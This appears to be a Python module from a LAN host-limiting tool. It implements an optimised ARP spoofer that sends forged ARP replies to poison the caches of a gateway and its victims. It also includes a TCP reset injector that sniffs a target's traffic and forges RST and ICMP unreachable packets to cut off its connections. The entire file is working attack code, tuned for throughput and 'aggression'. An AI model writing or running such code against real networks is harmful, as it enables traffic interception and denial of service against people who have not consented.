"""
Optimized ARP Spoofing Module - Maximum Power, Minimum Overhead
================================================================
Performance Optimizations:
1. Pre-built packet templates (construct ONCE, send MANY)
2. Batch packet sending with count parameter
3. Lock-free host snapshot pattern
4. Pre-computed sleep intervals (no random.uniform in hot loop)
5. Reduced object allocation in hot path


Target: 50%+ CPU reduction while maintaining 100% packet throughput
"""

import time
import random
import threading
import errno
from scapy.all import (
    ARP,
    Ether,
    sendp,
    sniff,
    IP,
    TCP,
    UDP,
    ICMP,
    get_if_hwaddr,
)  # pylint: disable=no-name-in-module

from .host import Host
from evillimiter.common.globals import BROADCAST
from evillimiter.console.io import IO


class ARPSpoofer(object):
    """
    High-Performance ARP Spoofer with Pre-built Packet Templates.

    Key Optimizations:
    ------------------
    1. Packet Template Caching: ARP packets are pre-built and cached per host.
       Only reconstructed when a host is added, not on every send cycle.

    2. Batch Sending: Uses sendp with list of packets and count parameter
       instead of multiple individual sendp calls.

    3. Lock-Free Snapshots: Uses dict.copy() for O(1) snapshot, minimizing
       lock hold time during iteration.

    4. Pre-computed Sleep Intervals: Avoids random.uniform() overhead in
       the hot loop by pre-generating a pool of intervals.
    """

    # Maximum consecutive network failures before emergency stop
    MAX_NETWORK_FAILURES = 5

    def __init__(self, interface, gateway_ip, gateway_mac):
        self.interface = interface
        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac

        # Get our own MAC address for packet construction
        try:
            self.own_mac = get_if_hwaddr(interface)
        except Exception:
            self.own_mac = None

        # Balanced Aggression: randomized interval between 0.5s - 0.8s
        # This achieves effectiveness without high CPU usage or network congestion
        self.interval_min = 0.5
        self.interval_max = 0.8

        # Pre-computed sleep intervals to avoid random.uniform in hot loop
        # Generates 100 random intervals upfront, cycles through them
        self._sleep_intervals = [
            random.uniform(self.interval_min, self.interval_max) for _ in range(100)
        ]
        self._sleep_idx = 0

        # Host tracking with packet cache: {host: {'pkt_to_gw': Packet, 'pkt_to_host': Packet}}
        self._hosts = {}
        self._hosts_lock = threading.Lock()
        self._running = False

        # Fail-safe tracking
        self.network_crashed = False
        self._failure_count = 0
        self._cleanup_callback = None  # Optional callback for emergency cleanup

    def _build_host_packets(self, host):
        """
        Build and cache packet objects for a specific host.
        Pre-building packets avoids layer construction overhead in hot loop.
        """
        # Packet 1: Tell gateway "host.ip is at our MAC" (victim -> gateway poisoning)
        pkt_to_gw = Ether(dst=self.gateway_mac) / ARP(
            op=2,
            psrc=host.ip,
            pdst=self.gateway_ip,
            hwdst=self.gateway_mac,
        )

        # Packet 2: Tell host "gateway is at our MAC" (gateway -> victim poisoning)
        pkt_to_host = Ether(dst=host.mac) / ARP(
            op=2,
            psrc=self.gateway_ip,
            pdst=host.ip,
            hwdst=host.mac,
        )

        return {
            "pkt_to_gw": pkt_to_gw,
            "pkt_to_host": pkt_to_host,
        }

    def add(self, host):
        """Add host with pre-built packet cache."""
        with self._hosts_lock:
            if host not in self._hosts:
                self._hosts[host] = self._build_host_packets(host)
        host.spoofed = True

    def remove(self, host, restore=True):
        """Remove host and optionally restore ARP tables."""
        with self._hosts_lock:
            self._hosts.pop(host, None)

        if restore:
            self._restore(host)

        host.spoofed = False

    def set_cleanup_callback(self, callback):
        """Set callback function to be called on network crash"""
        self._cleanup_callback = callback

    def start(self):
        thread = threading.Thread(target=self._spoof, args=[], daemon=True)

        self._running = True
        self.network_crashed = False
        self._failure_count = 0
        thread.start()

    def stop(self):
        self._running = False

    def _get_next_sleep_interval(self):
        """Get pre-computed sleep interval (avoids random.uniform in hot loop)."""
        interval = self._sleep_intervals[self._sleep_idx]
        self._sleep_idx = (self._sleep_idx + 1) % len(self._sleep_intervals)
        return interval

    def _spoof(self):
        """
        Optimized main spoofing loop with Balanced Aggression and Crash Protection.

        Optimizations:
        1. Lock-free snapshot: Dict copy is O(1), iteration is lock-free
        2. Pre-built packets: No Ether/ARP construction in loop
        3. Batch sending: sendp with list + count=2 for redundancy
        4. Pre-computed intervals: No random.uniform overhead
        """
        while self._running:
            # Lock-free snapshot: O(1) dict copy, release lock immediately
            with self._hosts_lock:
                hosts_snapshot = dict(self._hosts)

            for host, packets in hosts_snapshot.items():
                if not self._running:
                    return

                # Send pre-built packets with redundancy (count=2 per packet)
                # Using batch sending is more efficient than individual sendp calls
                if not self._safe_send_cached_packets(packets):
                    # Network failure detected, check if emergency stop needed
                    if self._failure_count >= self.MAX_NETWORK_FAILURES:
                        self._emergency_stop()
                        return
                    # Brief pause before retry
                    time.sleep(0.5)
                    break  # Skip to next iteration

            # Use pre-computed interval for balanced aggression (0.5-0.8s)
            time.sleep(self._get_next_sleep_interval())

    def _safe_send_cached_packets(self, packets):
        """
        Send pre-built packets with crash protection.
        Uses packet objects from cache for optimal performance.

        Returns:
            bool: True if successful, False if network failure occurred
        """
        try:
            # Batch send both packets with count=2 for redundancy
            # This is faster than calling sendp 4 times separately
            sendp(
                [packets["pkt_to_gw"], packets["pkt_to_host"]],
                verbose=0,
                iface=self.interface,
                count=2,  # Send each packet twice for redundancy
            )

            # Success: Reset failure counter
            self._failure_count = 0
            return True

        except OSError as e:
            # Network is down (errno 100), bad file descriptor (errno 9), or no device (errno 19)
            if e.errno in (
                errno.ENETDOWN,
                errno.EBADF,
                errno.ENODEV,
                errno.ENETUNREACH,
            ):
                self._failure_count += 1
                # Silent fail - don't spam console
                return False
            else:
                # Unexpected error, log once but don't crash
                if self._failure_count == 0:
                    IO.error(f"[ARPSpoofer] Unexpected network error: {str(e)}")
                self._failure_count += 1
                return False
        except Exception:
            # Any other exception (e.g., Scapy internal error)
            self._failure_count += 1
            return False

    def _safe_send_spoofed_packets(self, host):
        """
        Legacy method for compatibility - builds and sends packets for a host.
        For new code, use _safe_send_cached_packets with pre-built packets.
        """
        packets = self._build_host_packets(host)
        return self._safe_send_cached_packets(packets)

    def _send_spoofed_packets(self, host):
        """
        Legacy method (kept for compatibility).
        Use _safe_send_spoofed_packets instead for crash protection.
        """
        self._safe_send_spoofed_packets(host)

    def _restore(self, host):
        """
        Remaps host and gateway to their actual addresses with crash protection.
        """
        try:
            packets = [
                Ether(dst=BROADCAST)
                / ARP(
                    op=2,
                    psrc=host.ip,
                    hwsrc=host.mac,
                    pdst=self.gateway_ip,
                    hwdst=BROADCAST,
                ),
                Ether(dst=BROADCAST)
                / ARP(
                    op=2,
                    psrc=self.gateway_ip,
                    hwsrc=self.gateway_mac,
                    pdst=host.ip,
                    hwdst=BROADCAST,
                ),
            ]
            # Batch send restore packets
            sendp(packets, verbose=0, iface=self.interface, count=3)

        except OSError:
            # Network is down, can't restore - silent fail
            pass
        except Exception:
            # Any other error during restore - silent fail
            pass

    def _emergency_stop(self):
        """
        Emergency stop procedure when network crashes.
        Attempts to restore all hosts and triggers cleanup callback.
        """
        self.network_crashed = True
        self._running = False

        IO.error("[FAIL-SAFE] Network interface went down - Stopping attack...")

        # Attempt to restore all hosts (may fail if network is completely down)
        with self._hosts_lock:
            hosts_to_restore = list(self._hosts.keys())

        restored_count = 0
        for host in hosts_to_restore:
            try:
                self._restore(host)
                host.spoofed = False
                restored_count += 1
            except Exception:
                pass

        if restored_count > 0:
            IO.ok(f"[FAIL-SAFE] Attempted to restore {restored_count} host(s)")
        else:
            IO.error("[FAIL-SAFE] Could not restore hosts - network completely down")

        # Trigger cleanup callback if set
        if self._cleanup_callback:
            try:
                self._cleanup_callback()
            except Exception:
                pass


class TCPResetInjector(object):
    """
    Optimized Active Kill Blocker with Pre-built Packet Templates.

    Monitors target traffic and injects TCP RST/ICMP packets to instantly
    terminate connections instead of just silently dropping packets.

    Optimizations:
    1. Optimized BPF filter (tcp or udp from target)
    2. Batch RST packet sending
    3. Minimal object allocation in packet handler
    4. store=0 for memory efficiency

    Workflow:
    1. Sniffs outgoing packets from target device
    2. For TCP packets: Forges and injects TCP RST to both source and destination
    3. For UDP/other: Injects ICMP Destination Unreachable to target
    4. Runs in non-blocking daemon thread to avoid freezing the main spoofing loop
    5. Crash-proof: Handles network drops gracefully without spamming errors
    """

    MAX_NETWORK_FAILURES = 5

    def __init__(self, interface, target_ip, target_mac, gateway_ip, gateway_mac):
        self.interface = interface
        self.target_ip = target_ip
        self.target_mac = target_mac
        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac

        self._running = False
        self._lock = threading.Lock()
        self._failure_count = 0

    def start(self):
        """Start packet injection thread"""
        thread = threading.Thread(target=self._monitor_and_inject, args=[], daemon=True)
        with self._lock:
            self._running = True
            self._failure_count = 0
        thread.start()

    def stop(self):
        """Stop packet injection thread"""
        with self._lock:
            self._running = False

    def _monitor_and_inject(self):
        """
        Sniff packets from target and inject kill packets.
        Uses optimized BPF filter for kernel-level filtering.
        Crash-proof with automatic retry and graceful failure.
        """
        # Optimized BPF filter: capture TCP/UDP from target (more specific than just src host)
        bpf_filter = f"src host {self.target_ip} and (tcp or udp)"

        while self._running:
            try:
                sniff(
                    iface=self.interface,
                    filter=bpf_filter,
                    prn=self._process_packet,
                    stop_filter=lambda x: not self._running,
                    timeout=1,
                    store=0,  # Don't store packets in memory
                )
                # Reset failure count on successful sniff cycle
                self._failure_count = 0

            except OSError as e:
                # Network error (interface down, bad FD, etc.)
                if e.errno in (
                    errno.ENETDOWN,
                    errno.EBADF,
                    errno.ENODEV,
                    errno.ENETUNREACH,
                ):
                    self._failure_count += 1
                    if self._failure_count >= self.MAX_NETWORK_FAILURES:
                        # Silent stop after max failures
                        with self._lock:
                            self._running = False
                        return
                    # Brief pause before retry
                    time.sleep(1)
                else:
                    # Unexpected OSError
                    self._failure_count += 1
                    if self._failure_count >= self.MAX_NETWORK_FAILURES:
                        with self._lock:
                            self._running = False
                        return
                    time.sleep(1)

            except Exception:
                # Any other exception (Scapy internal errors, etc.)
                self._failure_count += 1
                if self._failure_count >= self.MAX_NETWORK_FAILURES:
                    # Silent stop
                    with self._lock:
                        self._running = False
                    return
                time.sleep(1)

    def _process_packet(self, packet):
        """
        Process captured packet and inject appropriate kill packet.
        Optimized with minimal object creation and batch sending.
        """
        with self._lock:
            if not self._running:
                return

        try:
            if packet.haslayer(IP):
                ip_layer = packet[IP]

                # Handle TCP: Send RST packets to both sides
                if packet.haslayer(TCP):
                    self._send_tcp_reset(ip_layer, packet[TCP])

                # Handle UDP: Send ICMP Destination Unreachable
                elif packet.haslayer(UDP):
                    self._send_icmp_unreachable(ip_layer)

        except Exception:
            pass

    def _safe_sendp(self, packet):
        """
        Send packet with crash protection.

        Returns:
            bool: True if successful, False if network failure
        """
        try:
            sendp(packet, verbose=0, iface=self.interface)
            return True
        except OSError as e:
            # Network errors - silent fail
            if e.errno in (
                errno.ENETDOWN,
                errno.EBADF,
                errno.ENODEV,
                errno.ENETUNREACH,
            ):
                return False
            return False
        except Exception:
            # Any other error
            return False

    def _send_tcp_reset(self, ip_layer, tcp_layer):
        """
        Forge and send TCP RST packets to terminate connection.
        Sends RST in both directions: target->source and source->target
        Optimized to batch-send both RST packets.
        """
        try:
            src_ip = ip_layer.src
            dst_ip = ip_layer.dst
            src_port = tcp_layer.sport
            dst_port = tcp_layer.dport
            seq = tcp_layer.ack  # Use received ACK as the sequence number
            ack = tcp_layer.seq + 1  # Increment their sequence

            # RST packet 1: From target to original destination (simulating target sending RST)
            rst_packet_1 = IP(src=src_ip, dst=dst_ip) / TCP(
                sport=src_port, dport=dst_port, seq=seq, ack=ack, flags="R"
            )

            # RST packet 2: From destination back to target (bidirectional kill)
            rst_packet_2 = IP(src=dst_ip, dst=src_ip) / TCP(
                sport=dst_port, dport=src_port, seq=ack, ack=seq, flags="R"
            )

            # Batch send both RST packets (more efficient than separate calls)
            sendp([rst_packet_1, rst_packet_2], verbose=0, iface=self.interface)

        except Exception:
            pass

    def _send_icmp_unreachable(self, ip_layer):
        """
        Send ICMP Destination Unreachable to kill UDP/other traffic.
        Crash-proof version.
        """
        try:
            src_ip = ip_layer.src
            dst_ip = ip_layer.dst

            # ICMP Destination Unreachable packet back to target
            icmp_packet = IP(src=dst_ip, dst=src_ip) / ICMP(type=3, code=1) / ip_layer

            self._safe_sendp(icmp_packet)

        except Exception:
            pass
